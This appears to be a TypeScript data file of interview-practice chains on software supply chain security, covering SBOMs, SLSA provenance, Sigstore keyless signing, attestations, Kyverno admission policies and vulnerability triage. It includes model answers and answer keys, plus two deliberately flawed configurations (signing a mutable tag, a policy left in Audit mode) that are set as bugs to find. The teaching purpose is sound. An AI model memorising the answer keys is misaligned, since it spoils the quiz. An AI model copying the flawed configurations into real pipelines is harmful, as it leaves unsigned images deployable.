import type { Topic } from '../schema'

export const topic: Topic = {
  slug: 'supply-chain',
  number: 15,
  title: 'Software supply chain security',
  tier: 'Tier 3 · Security',
  emoji: '⛓️',
  blurb: 'SBOM, SLSA, Sigstore, CI hardening.',
  chains: [
    // ───────────────────────── A. Threat model ─────────────────────────
    {
      id: 'sc-threat',
      title: 'The supply chain threat model',
      level: 'warmup',
      setup:
        "You're interviewing for a platform security role at a fintech. The interviewer opens with a broad question to see how you frame the problem.",
      steps: [
        {
          id: 'sc-threat-1',
          kind: 'open',
          interviewer:
            "When someone says 'software supply chain security', what are you actually defending against? Walk me through where an attacker can get in between a developer's keyboard and production.",
          modelAnswer:
            "I split it into two questions: what is in the software, and how was it built. The first is about inputs. A dependency can be typosquatted, a legitimate maintainer can turn malicious or be socially engineered, or a maintainer's publish token can be stolen and used to push a poisoned release.\n\nThe second is about the build path. If an attacker controls the build system, as in SolarWinds, the source can be clean and the shipped binary still malicious. The same applies to CI itself: a third-party action that gets compromised, a workflow that runs untrusted pull request code with secrets, or a self-hosted runner that is shared and persistent.\n\nSo the controls map to those two halves. For inputs I want lockfiles, pinned digests, scanning and a review process for new dependencies. For the build path I want hermetic, ephemeral builds, signed provenance, and verification at deploy time so that production only runs what my pipeline built. My recommendation is to start by hardening CI and the deploy gate, because that is where one control covers every service. I would measure coverage as the percentage of production images with verified provenance.",
          keyPoints: [
            'Separates what is in the software (inputs) from how it was built (build integrity)',
            'Names input attacks: typosquatting, malicious maintainer, stolen publish token',
            'Names build attacks: compromised build system, poisoned CI action',
            'Maps each half to controls: scanning and pinning vs provenance and signing',
            'Ends with verification at deploy time and a measurable coverage metric',
          ],
        },
        {
          id: 'sc-threat-2',
          kind: 'oneword',
          bridge: "Good framing. Let me check you know the vocabulary for the input side.",
          interviewer:
            "An attacker publishes 'reqeusts' to PyPI hoping developers mistype the name of a popular library. What is this attack called?",
          accepted: ['typosquatting', 'typo squatting', 'typo-squatting', 'typosquat'],
          explanation:
            "Typosquatting registers a package name that is a likely misspelling of a popular one. It relies on human error rather than any compromise of the real package, which is why registry-side name checks and an internal allowlist or proxy help.",
        },
        {
          id: 'sc-threat-3',
          kind: 'mcq',
          bridge: 'Right. Now the build side. Think about the SolarWinds incident.',
          interviewer:
            'In the SolarWinds attack, the source repository was reviewed and looked clean, yet customers received a backdoored update. What does that case teach you most directly?',
          options: [
            {
              text: 'Code review of every commit is sufficient if reviewers are careful',
              why: 'Review only covers source. The malicious code was injected during the build, so the reviewed source never contained it.',
            },
            {
              text: 'The build system is part of the attack surface, and output must be provably tied to reviewed source',
              why: 'This is the lesson that motivated provenance and frameworks like SLSA: you need evidence that the artifact came from the expected source through a trusted, isolated build.',
            },
            {
              text: 'Dependencies should always be vendored into the repository',
              why: 'Vendoring helps with input integrity but would not have stopped tampering that happens inside the build process itself.',
            },
            {
              text: 'Scanning the final binary for known CVEs would have caught it',
              why: 'A CVE scanner only matches known vulnerabilities in known components. A novel implant has no CVE and would pass.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'sc-threat-4',
          kind: 'open',
          bridge: "Exactly. Let's take a harder one, where the build was fine and the source itself was the problem.",
          interviewer:
            "The xz-utils backdoor was introduced by a long-term co-maintainer who earned trust over time, and part of the payload lived in release tarballs rather than the git tree. Which of your controls would have helped, and which would not?",
          modelAnswer:
            "Honestly, most automated controls would not have caught the intent. A scanner has no CVE to match, a signature would have been valid because the maintainer was legitimate, and provenance would have faithfully recorded a build of malicious inputs.\n\nWhat does help is narrowing the gap between source and artifact. Part of that attack relied on release tarballs containing files that were not in git. If I build from a tagged commit in a hermetic environment instead of consuming upstream tarballs, and compare the two, that class of trick becomes visible. Pinned versions with delayed adoption also give the community time to notice, so a cooldown of a few days on new releases through Renovate is cheap insurance.\n\nBeyond that it is detection and blast-radius work: reproducible builds, minimal base images so fewer privileged libraries are present, and runtime monitoring for anomalies. I would be upfront with the business that supply chain controls reduce and shift risk, but a trusted insider upstream is a residual risk we accept and monitor, not one we eliminate.",
          keyPoints: [
            'Admits signatures, scanning and provenance would not detect a legitimately signed malicious change',
            'Notes the source-versus-tarball gap and building from the git tag',
            'Suggests a release cooldown and slow adoption of brand-new versions',
            'Mentions reproducible builds and runtime detection as defense in depth',
            'Frames it as residual risk, not a solved problem',
          ],
        },
      ],
      takeaway:
        'Separate input integrity from build integrity, know which controls address which, and be honest about residual risk such as a trusted malicious maintainer.',
    },

    // ───────────────────────── B. SBOM ─────────────────────────
    {
      id: 'sc-sbom',
      title: 'SBOMs: what they give you and what they do not',
      level: 'warmup',
      setup:
        "The interviewer's company just received a customer questionnaire asking for an SBOM for every container image you ship.",
      steps: [
        {
          id: 'sc-sbom-1',
          kind: 'open',
          interviewer:
            'What is an SBOM, which formats would you consider, and how would you produce one in CI? Also, does having one tell me the image is safe?',
          modelAnswer:
            "An SBOM is a machine-readable inventory of the components inside an artifact: packages, versions, licenses and, ideally, the relationships between them. The two mainstream formats are SPDX, which grew out of license compliance and is an ISO standard, and CycloneDX, which came from the security community and has strong support for vulnerability and dependency graph use. Most tools can emit either, so I would pick what my customers and scanners consume. For us that is usually CycloneDX JSON.\n\nIn CI I would generate it from the built image, not from the source manifest, with Syft, so it reflects OS packages and what really ended up in the layers. Then I would store it next to the image as an attestation so it travels with the digest.\n\nAn SBOM does not make anything safe. It is an inventory claim. It does not say the components are free of vulnerabilities, and unless it is signed and bound to a digest it does not prove it describes this exact artifact or that nobody edited it. Its value is speed during an incident: when the next Log4Shell lands, I can query inventories instead of rebuilding to find who is affected.",
          keyPoints: [
            'Defines SBOM as an inventory of components and versions',
            'Names SPDX and CycloneDX and when each is typically used',
            'Generates from the built image with Syft rather than only from manifests',
            'States an SBOM is not proof of integrity or safety',
            'Binds it to the image digest via signing or attestation',
          ],
          code: {
            lang: 'bash',
            caption: 'Generate an SBOM from the built image and keep it for later queries.',
            source:
              'syft ghcr.io/acme/app:1.4.2 -o cyclonedx-json=sbom.cdx.json\nsyft ghcr.io/acme/app:1.4.2 -o spdx-json=sbom.spdx.json',
          },
        },
        {
          id: 'sc-sbom-2',
          kind: 'code-fill',
          bridge: "That's the right distinction. Let me see that you can drive the tool.",
          interviewer:
            'Fill in the blank so Syft writes a CycloneDX JSON SBOM to a file.',
          lang: 'bash',
          template: 'syft ghcr.io/acme/app:1.4.2 -o ___=sbom.cdx.json',
          blanks: [['cyclonedx-json', 'cyclonedx-json@1.5']],
          explanation:
            'Syft takes -o format=filename. cyclonedx-json selects CycloneDX in JSON; cyclonedx-xml and spdx-json are the other common choices. Naming a file after the equals sign writes to it instead of stdout.',
        },
        {
          id: 'sc-sbom-3',
          kind: 'mcq',
          bridge: 'Good. Now the integrity point you raised.',
          interviewer:
            "A customer receives your SBOM as a plain JSON file attached to an email. Which statement about its trustworthiness is most accurate?",
          options: [
            {
              text: 'It is trustworthy because it was generated by an automated tool',
              why: 'Automation does not give integrity. Anyone in the path can edit a plain JSON file, and nothing ties it to a specific image.',
            },
            {
              text: 'It is trustworthy as long as the format is SPDX, which is ISO standardised',
              why: 'Standardisation defines the schema, not authenticity. Both SPDX and CycloneDX are just data until signed.',
            },
            {
              text: 'It is only a claim until it is signed and bound to the image digest, for example as an attestation',
              why: 'Binding the SBOM to a digest and signing it lets a consumer verify who produced it and which exact artifact it describes.',
            },
            {
              text: 'It is trustworthy if it lists more than 100 components',
              why: 'Component count says nothing about accuracy or authenticity; a short list can be right and a long one can be forged.',
            },
          ],
          answerIndex: 2,
        },
        {
          id: 'sc-sbom-4',
          kind: 'open',
          bridge: "Okay. Let's use it operationally. A critical vulnerability in a popular logging library was just announced.",
          interviewer:
            "It's 9am, a critical CVE is public for a widely used logging library, and the CISO asks 'are we affected, and where?' How does your SBOM program change the next hour?",
          modelAnswer:
            "Without SBOMs I would be grepping lockfiles across repositories and guessing about base images. With them stored per image digest, I can answer from a query. I keep SBOMs in a searchable store, or Dependency-Track, keyed by digest, and I ask which digests contain that package at an affected version.\n\nThe second query matters more: which of those digests are actually running in production right now. I join the SBOM inventory with what the cluster reports, using the image digests from pod specs. That turns a list of hundreds of images into the few that need action today.\n\nThen I prioritise. Is the vulnerable code reachable, is the service internet-facing, is there a fix available? For the ones not affected I publish a VEX statement so customers and scanners stop flagging them.\n\nI would measure time from advisory to a complete affected-list, and the time to patch the internet-facing ones. The caveat is that SBOM accuracy decides everything. If it was generated from source manifests only, vendored or statically linked copies are missed, so I generate from the built image and treat gaps as a known limitation.",
          keyPoints: [
            'Queries SBOMs by package and version across stored inventories',
            'Joins with what is actually deployed using image digests',
            'Prioritises by reachability, exposure and fix availability',
            'Publishes VEX for not-affected components',
            'Acknowledges SBOM accuracy limits such as vendored or static copies',
          ],
        },
      ],
      takeaway:
        'An SBOM is an inventory, valuable for incident response speed, but only trustworthy when signed and bound to an image digest. It says nothing about build integrity.',
    },

    // ───────────────────────── C. SLSA ─────────────────────────
    {
      id: 'sc-slsa',
      title: 'SLSA and build provenance',
      level: 'core',
      setup:
        "The interviewer's team wants to adopt SLSA and wants to know whether you understand what it does and does not guarantee.",
      steps: [
        {
          id: 'sc-slsa-1',
          kind: 'open',
          interviewer:
            "Explain SLSA to a skeptical engineering manager. What problem does it solve that an SBOM does not, and what do the levels mean in practice?",
          modelAnswer:
            "SLSA is a framework for build integrity. An SBOM tells you what is inside an artifact. SLSA tells you where it came from and how it was built: which source commit, which builder, which inputs. That evidence is called provenance. Without it, a binary in the registry is just a binary, and you cannot tell if it came from your pipeline or from someone's laptop.\n\nIn the current Build track the levels are roughly these. Level 1 means provenance exists, even if unsigned, so it is useful for visibility but easy to forge. Level 2 means the build runs on a hosted build service that generates and signs the provenance, so a consumer can detect tampering after the build. Level 3 means the build platform itself is hardened: builds are isolated from each other, and the signing material is not accessible to the user-defined build steps, so a compromised build script cannot forge its own provenance.\n\nFor the manager, I would pitch it as a ladder. GitHub Actions with artifact attestations gets us to roughly level 2 quickly, and reusable workflows with isolation moves toward level 3. The value only materialises if something verifies the provenance at deploy time.",
          keyPoints: [
            'Distinguishes provenance and build integrity from component inventory',
            'Level 1: provenance exists; Level 2: hosted build with signed provenance',
            'Level 3: hardened platform, isolated builds, signing keys unreachable by build steps',
            'Notes value depends on verification at deploy time',
            'Gives a pragmatic adoption path',
          ],
        },
        {
          id: 'sc-slsa-2',
          kind: 'oneword',
          bridge: "Good. You used the key term, so let me have you name it precisely.",
          interviewer:
            'What is the name for the signed metadata describing which source, builder and inputs produced an artifact?',
          accepted: ['provenance', 'build provenance', 'slsa provenance'],
          explanation:
            'Provenance is the verifiable record of how an artifact was produced. In SLSA it is an attestation, typically in-toto format, naming the subject digest, the builder identity, and the source and build parameters.',
        },
        {
          id: 'sc-slsa-3',
          kind: 'mcq',
          bridge: "Now let's test the limits of level 3.",
          interviewer:
            'Your build reaches SLSA Build level 3 and every image has signed provenance. Which attack is still NOT prevented by that alone?',
          options: [
            {
              text: 'A developer pushing a locally built binary to the production registry',
              why: 'Provenance verification would reject this, since the artifact would lack provenance from the trusted builder.',
            },
            {
              text: 'A compromised build step forging provenance for a different source commit',
              why: 'Level 3 requires signing material to be inaccessible to user-defined build steps, which is specifically meant to block this.',
            },
            {
              text: 'A malicious change merged to the main branch through the normal review process',
              why: 'Provenance faithfully records that this commit was built here. It does not judge whether the commit itself is malicious, so source review and other controls are still needed.',
            },
            {
              text: 'Tampering with the image in the registry after the build',
              why: 'Signed provenance is bound to the digest, so any modified image will not match and verification fails.',
            },
          ],
          answerIndex: 2,
        },
        {
          id: 'sc-slsa-4',
          kind: 'open',
          bridge: 'Exactly, provenance is evidence, not a verdict. So how do you make it do work?',
          interviewer:
            "You've got provenance on every build. Someone asks, 'so what actually checks it?' Describe the verification policy you would enforce and where.",
          modelAnswer:
            "Provenance by itself is a log nobody reads. I would enforce it at two points. In the registry-to-cluster path, an admission policy verifies that each image digest has a valid signature and provenance attestation, and that the signer identity is our release workflow on the main branch of our organisation's repositories. That identity check is the important part, because a valid signature from some other repo is worthless.\n\nSecond, inside the provenance I check the content, not just its existence: source repository matches the expected one, the builder is our trusted reusable workflow, and the build was triggered from a protected ref, not a pull request.\n\nI would roll it out in audit mode first, measure how many running images would be rejected, fix the stragglers such as old third-party images, then switch to enforce. For third-party images I would mirror them into our registry through a pipeline that re-attests them, since I cannot demand upstream provenance for everything.\n\nThe metric I would track is the percentage of running workloads with verified provenance, plus any policy exceptions with owners and expiry dates.",
          keyPoints: [
            'Enforces at admission or deploy time, not just generating provenance',
            'Verifies signer identity, not only that a signature exists',
            'Checks provenance content: repo, builder, ref',
            'Rolls out audit-first, then enforce, with an exception process',
            'Handles third-party images by mirroring and re-attesting',
          ],
          code: {
            lang: 'bash',
            caption: 'Verify GitHub-generated provenance for an image by digest.',
            source:
              'gh attestation verify oci://ghcr.io/acme/app@sha256:<digest> \\\n  --owner acme \\\n  --signer-workflow acme/platform/.github/workflows/release.yml',
          },
        },
      ],
      takeaway:
        'SLSA proves how an artifact was built, not that the source is benign. Provenance only matters when a verifier checks signer identity and content at deploy time.',
    },

    // ───────────────────────── D. Sigstore keyless ─────────────────────────
    {
      id: 'sc-sigstore',
      title: 'Sigstore and keyless signing',
      level: 'core',
      setup:
        "The interviewer's team currently stores a long-lived cosign private key as a CI secret and wants to know if there is a better way.",
      steps: [
        {
          id: 'sc-sigstore-1',
          kind: 'open',
          interviewer:
            "We sign images with a cosign key stored in a CI secret. Someone suggested 'keyless signing'. How does that work, what are Fulcio and Rekor for, and what do we trade off?",
          modelAnswer:
            "Keyless signing removes the long-lived private key. In GitHub Actions, the job gets a short-lived OIDC token from GitHub that states who it is: the repository, workflow and ref. Cosign generates an ephemeral keypair locally and sends the OIDC token to **Fulcio**, the certificate authority. Fulcio checks the token and issues a short-lived certificate, valid for minutes, that binds the public key to that identity. Cosign signs the image digest and discards the private key.\n\n**Rekor** is the transparency log. The signature and certificate are recorded in an append-only log with a timestamp, so verification can prove the signing happened while the certificate was valid, even though the certificate has long expired.\n\nAt verification time, I do not ask 'is this signed by key X', I ask 'was it signed by this workflow identity from this issuer', using certificate identity and OIDC issuer flags.\n\nThe trade-offs: no key to steal or rotate, and an audit trail. But you depend on the public Sigstore services unless you run a private instance, and your trust now rests on the identity policy being tight. A loose regexp on the identity would accept anything from any repo in your organisation.",
          keyPoints: [
            'Explains OIDC identity token from the CI provider',
            'Fulcio issues short-lived certificate bound to that identity',
            'Rekor transparency log records the signature for later verification',
            'Verification checks identity and issuer rather than a key',
            'Trade-offs: availability of public services and the strictness of identity policy',
          ],
          code: {
            lang: 'yaml',
            caption: 'Release job that signs by digest with no stored key.',
            source:
              'permissions:\n  contents: read\n  packages: write\n  id-token: write\n\nsteps:\n  - uses: sigstore/cosign-installer@<full-commit-sha>\n  - run: cosign sign --yes ghcr.io/acme/app@\${{ steps.build.outputs.digest }}',
          },
        },
        {
          id: 'sc-sigstore-2',
          kind: 'code-fill',
          bridge: "Good. Now the verifying side, since that's where mistakes happen.",
          interviewer:
            'Complete the verification command so it accepts only images signed by our release workflow through GitHub Actions.',
          lang: 'bash',
          template:
            'cosign verify \\\n  --___ https://github.com/acme/app/.github/workflows/release.yml@refs/heads/main \\\n  --certificate-oidc-issuer ___ \\\n  ghcr.io/acme/app@sha256:<digest>',
          blanks: [
            ['certificate-identity'],
            ['https://token.actions.githubusercontent.com'],
          ],
          explanation:
            'Keyless verification needs both the expected certificate identity (the workflow ref that signed) and the OIDC issuer (GitHub Actions uses token.actions.githubusercontent.com). Omitting either leaves the policy too broad.',
        },
        {
          id: 'sc-sigstore-3',
          kind: 'code-bug',
          bridge: "Now let me show you a release job that someone wrote. Find the problem.",
          interviewer:
            'This workflow signs the image after pushing it. Click the line that undermines the guarantee.',
          code: {
            lang: 'yaml',
            source:
              'name: release\non:\n  push:\n    tags: ["v*"]\npermissions:\n  contents: read\n  packages: write\n  id-token: write\njobs:\n  publish:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: sigstore/cosign-installer@<full-commit-sha>\n      - run: cosign sign --yes ghcr.io/acme/app:latest',
          },
          bugLines: [14],
          explanation:
            'Signing a mutable tag is the problem. latest can be repointed to a different image after signing, and cosign resolves the tag to whatever digest it currently points to, so you may sign something other than what you built. Sign the immutable digest produced by the build step, and deploy by digest.',
          fixedSource:
            '      - run: cosign sign --yes ghcr.io/acme/app@\${{ steps.build.outputs.digest }}',
        },
        {
          id: 'sc-sigstore-4',
          kind: 'mcq',
          bridge: 'Yes. One more on the transparency side.',
          interviewer:
            'The Fulcio certificate used to sign last month expired after about ten minutes. Why can a verifier still trust that signature today?',
          options: [
            {
              text: 'Because cosign automatically renews certificates in the background',
              why: 'Certificates are not renewed. The private key was discarded after signing, so there is nothing to renew.',
            },
            {
              text: 'Because Rekor holds a signed entry showing the signature was created during the certificate validity window',
              why: 'The transparency log entry gives a trusted timestamp, so the verifier can confirm the certificate was valid at signing time even though it has since expired.',
            },
            {
              text: 'Because verifiers ignore certificate expiry for container images',
              why: 'Expiry is not ignored; verification relies on proof of when the signing occurred to evaluate validity at that time.',
            },
            {
              text: 'Because the OIDC token is stored in the image manifest',
              why: 'The OIDC token is not embedded in the image; only the resulting certificate and signature are stored.',
            },
          ],
          answerIndex: 1,
        },
      ],
      takeaway:
        'Keyless signing swaps a stealable key for a verifiable identity. Sign digests, and make verification pin the exact workflow identity and issuer.',
    },

    // ───────────────────────── E. Attestations ─────────────────────────
    {
      id: 'sc-attest',
      title: 'in-toto attestations and GitHub artifact attestations',
      level: 'deep',
      setup:
        "The interviewer wants to see whether you can attach more than a bare signature to an image, and how GitHub's built-in feature compares with doing it yourself.",
      steps: [
        {
          id: 'sc-attest-1',
          kind: 'open',
          interviewer:
            "What is the difference between signing an image and attesting something about it? When would you use GitHub's artifact attestations rather than assembling cosign and in-toto yourself?",
          modelAnswer:
            "A signature says 'this identity vouches for this digest' and nothing more. An attestation is a signed statement with a payload about the digest: it follows the in-toto format, with a subject, a predicate type, and the predicate body. Examples are SLSA provenance, an SBOM, or a vulnerability scan result. So I can say not only who signed, but what they claim: this image was built from this commit by this workflow, or scanned clean at this time.\n\nI can assemble that with cosign attest and a predicate file, which gives full control over predicate types and storage, and works from any CI that can produce an OIDC identity.\n\nGitHub's artifact attestations, through the attest-build-provenance action, do the signing with Sigstore using the workflow's identity and give verification with the gh CLI. It is the lowest-effort way to get signed provenance with the right identity fields, and is a good default if we are all-in on GitHub. I would roll my own for custom predicates, multi-CI estates, or when verification needs to run in Kyverno using cosign semantics.\n\nEither way the rule is the same: bind to the digest, and verify the signer identity and predicate type at the consumer.",
          keyPoints: [
            'Signature vouches for a digest; attestation adds a typed signed claim',
            'in-toto structure: subject, predicate type, predicate',
            'Examples: provenance, SBOM, vuln scan',
            'GitHub attestations as the low-effort default on GitHub',
            'Custom cosign attest for custom predicates or multi-CI',
          ],
        },
        {
          id: 'sc-attest-2',
          kind: 'code-fill',
          bridge: "Okay. Let me see you wire up the GitHub side.",
          interviewer:
            'Fill in the permissions a job needs to create a GitHub artifact attestation and push it to the registry.',
          lang: 'yaml',
          template:
            'permissions:\n  contents: read\n  packages: write\n  id-token: ___\n  attestations: ___',
          blanks: [['write'], ['write']],
          explanation:
            'The job needs id-token: write to request the OIDC token used for keyless signing and attestations: write to store the attestation. packages: write is needed when pushing the image and attestation to GHCR.',
        },
        {
          id: 'sc-attest-3',
          kind: 'mcq',
          bridge: 'Good. Now the consumer side.',
          interviewer:
            "A deploy gate verifies that an image has a valid signed attestation of any type from any workflow in your GitHub organisation. What is the most serious gap?",
          options: [
            {
              text: 'It will be slow because attestations are large',
              why: 'Performance is a minor concern compared with a missing security check.',
            },
            {
              text: 'Any repository in the org, including a low-trust one with weak review, can produce an image that passes',
              why: 'The policy is too loose. It should pin the specific repository, workflow path and ref, and the predicate type, so only the trusted release pipeline qualifies.',
            },
            {
              text: 'Attestations cannot be verified offline',
              why: 'That may be true in some setups, but it is not a security gap in the policy as described.',
            },
            {
              text: 'The attestation would not be bound to the image digest',
              why: 'Attestations are bound to the subject digest by construction; that part is not the weakness here.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'sc-attest-4',
          kind: 'open',
          bridge: "Right, identity scoping is where policies go soft. Let's design the whole attestation set for one service.",
          interviewer:
            "Design the set of attestations you'd attach to each release image of a payments service, and what the deploy gate checks before admitting it.",
          modelAnswer:
            "I would attach three attestations to each image digest. First, SLSA provenance from the build, produced by our trusted reusable workflow. Second, a CycloneDX SBOM generated from the final image. Third, a vulnerability scan attestation recording scanner, database timestamp, and findings above threshold, so the scan result is evidence, not a claim.\n\nThe deploy gate, as a Kyverno policy, checks that the image is referenced by digest, that a signature exists from our release workflow identity on a protected ref, that provenance has the expected source repository, and that a scan attestation exists no older than, say, 24 hours with zero unwaived critical findings. For a payments service I would also require a recent scan because the vulnerability database moves faster than releases.\n\nTrade-off: every extra required attestation is another way for a deploy to be blocked, including during an incident. So I would keep a break-glass path with an audit trail and a short expiry, and I would ask what the recovery plan is if Rekor or the registry is unreachable. I would measure the block rate and the time to remediate blocked deploys.",
          keyPoints: [
            'Provenance, SBOM and scan result as separate typed attestations',
            'Gate checks digest reference, signer identity, protected ref',
            'Scan attestation freshness window',
            'Break-glass path with audit and expiry',
            'Considers outage or availability of the verification dependencies',
          ],
        },
      ],
      takeaway:
        'Attestations make claims verifiable. Pin identity, predicate type and freshness at the gate, and design an audited emergency path.',
    },

    // ───────────────────────── F. Admission enforcement ─────────────────────────
    {
      id: 'sc-enforce',
      title: 'Admission control for signatures',
      level: 'core',
      setup:
        "The interviewer's cluster accepts any image from any registry today. You're asked to make unsigned images undeployable.",
      steps: [
        {
          id: 'sc-enforce-1',
          kind: 'open',
          interviewer:
            "How would you make the cluster reject unsigned images? Compare Kyverno and OPA Gatekeeper for this job, and tell me how you'd roll it out without breaking production.",
          modelAnswer:
            "I would use an admission webhook that intercepts Pod creation, resolves the image to a digest, and verifies the signature and attestations before admitting. Kyverno has this built in with verifyImages rules, including keyless verification with identity and issuer, and it can mutate tags to digests. Gatekeeper is a general policy engine using Rego, and by itself it cannot reach the registry to verify signatures. It needs an external data provider such as Ratify. So for this specific job Kyverno is less moving parts. If we already run Gatekeeper for lots of other policy, I would weigh consistency against adding a provider.\n\nFor rollout I would start in audit mode, collect violations for a couple of weeks, and fix or exempt each one. Then I would enforce namespace by namespace, starting with the ones we own, and exclude system namespaces explicitly.\n\nOne version caveat: newer Kyverno releases are steering people from ClusterPolicy toward the CEL-based policy types such as ImageValidatingPolicy, so check which API your version prefers before writing new policies.\n\nThe operational risk is the webhook itself. If it fails closed and goes down, no pods can start, including the controller's own. I would run multiple replicas, exclude the policy engine's namespace, and decide the failure policy deliberately. I would watch admission latency and the denial rate.",
          keyPoints: [
            'Admission webhook verifies signature before the pod is admitted',
            'Kyverno verifyImages is built in; Gatekeeper needs an external data provider',
            'Audit first, then enforce by namespace',
            'Webhook availability and failure policy trade-off',
            'Exclude system namespaces; monitor latency and denials',
          ],
        },
        {
          id: 'sc-enforce-2',
          kind: 'code-bug',
          bridge: "That's a solid plan. Here's the policy someone drafted for it. It is deployed, yet unsigned images still start.",
          interviewer:
            'Unsigned images are still being admitted with this Kyverno policy applied. Click the line responsible.',
          code: {
            lang: 'yaml',
            source:
              'apiVersion: kyverno.io/v1\nkind: ClusterPolicy\nmetadata:\n  name: require-signed-images\nspec:\n  validationFailureAction: Audit\n  webhookTimeoutSeconds: 30\n  rules:\n    - name: verify-signature\n      match:\n        any:\n          - resources:\n              kinds:\n                - Pod\n      verifyImages:\n        - imageReferences:\n            - "ghcr.io/acme/*"\n          attestors:\n            - entries:\n                - keyless:\n                    subject: "https://github.com/acme/app/.github/workflows/release.yml@refs/heads/main"\n                    issuer: "https://token.actions.githubusercontent.com"',
          },
          bugLines: [6],
          explanation:
            'Audit mode only records violations in policy reports and lets the request through. Enforce is needed to actually block admission. Audit is the right first step in a rollout, but leaving it there means the control does nothing.',
          fixedSource: '  validationFailureAction: Enforce',
        },
        {
          id: 'sc-enforce-3',
          kind: 'mcq',
          bridge: 'Right. Another subtle point about what this policy covers.',
          interviewer:
            'The policy above only lists imageReferences for "ghcr.io/acme/*". A developer deploys a pod using docker.io/someone/tool:latest. What happens, and what is the right fix?',
          options: [
            {
              text: 'It is blocked, because anything unmatched is treated as unsigned',
              why: 'Verification rules apply only to images matching imageReferences. Unmatched images are not evaluated by this rule at all.',
            },
            {
              text: 'It is admitted because no rule matches it; add a policy that requires all images to match an approved registry or be verified',
              why: 'Unmatched images fall through. The fix is a deny-by-default stance: restrict registries to an approved list and verify everything in it, so the policy cannot be bypassed by pointing elsewhere.',
            },
            {
              text: 'It is admitted but flagged for review by Rekor',
              why: 'Rekor is a transparency log for signatures, not an admission reviewer, and plays no role here.',
            },
            {
              text: 'It is admitted only if the image has fewer than 10 vulnerabilities',
              why: 'This policy does no vulnerability counting; that would be a separate check.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'sc-enforce-4',
          kind: 'open',
          bridge: 'Exactly, allowlists beat blocklists. One last operational scenario.',
          interviewer:
            "Production is degraded at 2am and the fix is a hotfix image that failed to get signed because the signing step is down. The policy is in Enforce. What do you do, and what would you have built beforehand?",
          modelAnswer:
            "First, I would not disable the whole policy. That removes the control for every namespace and usually gets forgotten. What I want beforehand is a narrow, audited break-glass mechanism: a PolicyException for a single namespace and image digest, with an expiry, created through a reviewed path and alerting the security channel when used.\n\nSo at 2am, I would use that: an on-call engineer with the right role creates a time-boxed exception for exactly this digest, deploys, and the exception expires on its own. The next morning we sign the image properly, remove the exception, and review why the signing step failed.\n\nI would also reduce how often this happens. The signing dependency should be resilient: signing runs in the same workflow as the build so there is one failure domain, and I would monitor Fulcio and Rekor availability. If we cannot tolerate the public services being down, I would consider a private Sigstore instance.\n\nI would track the number of break-glass uses per quarter. If it is more than a handful, the control is too fragile and I would fix the pipeline, not normalise the exception.",
          keyPoints: [
            'Does not disable the whole policy',
            'Uses a narrow, time-boxed exception tied to a digest',
            'Exception creation is audited and alerts security',
            'Follow-up: sign properly, remove the exception, postmortem',
            'Reduces fragility of the signing dependency',
          ],
        },
      ],
      takeaway:
        'Enforcement needs Enforce mode, a deny-by-default registry allowlist, and a narrow audited break-glass. Watch webhook availability.',
    },

    // ───────────────────────── G. Vulnerability scanning and triage ─────────────────────────
    {
      id: 'sc-scan',
      title: 'Scanning, triage, VEX and patch SLAs',
      level: 'core',
      setup:
        "The interviewer's pipeline scans images, but developers have learned to ignore 400-finding reports.",
      steps: [
        {
          id: 'sc-scan-1',
          kind: 'open',
          interviewer:
            "Our scanner reports hundreds of findings per image and the team ignores them. How would you make vulnerability management useful, and what policy would you put in CI?",
          modelAnswer:
            "The problem is signal, not detection. I would cut the volume first: use minimal or distroless base images so there are fewer packages to flag, and rebuild regularly so base image fixes flow in. Then filter: ignore findings with no available fix, since the developer cannot act on them, but track them separately.\n\nFor prioritisation, severity alone is a poor ranking. I would combine CVSS severity with exploitability signals, such as whether it is in the CISA known exploited list or has a high EPSS score, plus reachability: is the vulnerable function used, is the service internet-facing. Where we determine a finding is not exploitable in our context, we record a **VEX** statement so scanners suppress it with a documented reason instead of a silent ignore.\n\nIn CI I would fail the build on fixable HIGH and CRITICAL findings, and only on new ones introduced by the change, so teams are not blocked by old debt. Everything else goes to a ticket queue with a patch SLA, for example days for critical and exploited, weeks for high.\n\nI would measure the age of open criticals and the percentage of SLA breaches.",
          keyPoints: [
            'Reduces noise with minimal bases and fix-available filtering',
            'Prioritises by exploitability and reachability, not only CVSS',
            'Uses VEX to record not-affected decisions',
            'CI gate on fixable high or critical, ideally only new findings',
            'Patch SLAs by severity with age metrics',
          ],
        },
        {
          id: 'sc-scan-2',
          kind: 'code-fill',
          bridge: "Good. Let's make the gate concrete.",
          interviewer:
            'Fill in the Trivy command so it fails the build with a non-zero status on HIGH or CRITICAL findings, skipping vulnerabilities that have no fix available.',
          lang: 'bash',
          template:
            'trivy image --severity HIGH,CRITICAL --exit-code ___ --___ ghcr.io/acme/app:1.4.2',
          blanks: [['1'], ['ignore-unfixed']],
          explanation:
            'Trivy returns exit code 0 by default even when it finds issues; --exit-code 1 makes findings fail the step. --ignore-unfixed hides vulnerabilities with no available patch, which keeps the gate actionable.',
        },
        {
          id: 'sc-scan-3',
          kind: 'mcq',
          bridge: "Now a prioritisation judgement call.",
          interviewer:
            'You have two findings. A: CVSS 9.8 in a library that is present in the image but never loaded by your service. B: CVSS 7.5 in your public-facing HTTP parser, listed as actively exploited. Which do you patch first, and why?',
          options: [
            {
              text: 'A, because the CVSS score is higher',
              why: 'CVSS measures theoretical severity, not whether it is reachable or exploited in your environment.',
            },
            {
              text: 'B, because it is reachable on an internet-facing path and known to be exploited; A can be documented via VEX if truly unreachable',
              why: 'Exploitability and exposure beat raw score. A may still be fixed later and recorded as not affected if you can show the code is not reachable.',
            },
            {
              text: 'Neither, because both are below the SLA threshold',
              why: 'An actively exploited issue on a public path is exactly what a fast SLA should cover.',
            },
            {
              text: 'Both at the same time, because prioritisation is not needed',
              why: 'Teams have limited capacity; skipping prioritisation delays the issue that actually matters.',
            },
          ],
          answerIndex: 1,
        },
        {
          id: 'sc-scan-4',
          kind: 'oneword',
          bridge: 'Right. You mentioned recording the decision. What is the standard name?',
          interviewer:
            'What is the acronym for the document format that states whether a product is actually affected by a known vulnerability, letting scanners suppress false positives with a reason?',
          accepted: ['vex', 'vulnerability exploitability exchange'],
          explanation:
            'VEX (Vulnerability Exploitability eXchange) carries statuses such as not_affected, affected, fixed and under_investigation, with a justification. It pairs with an SBOM so consumers can filter noise.',
        },
      ],
      takeaway:
        'Raise the signal: smaller images, fix-available gates, prioritisation by exploitability and exposure, and VEX for documented non-issues.',
    },
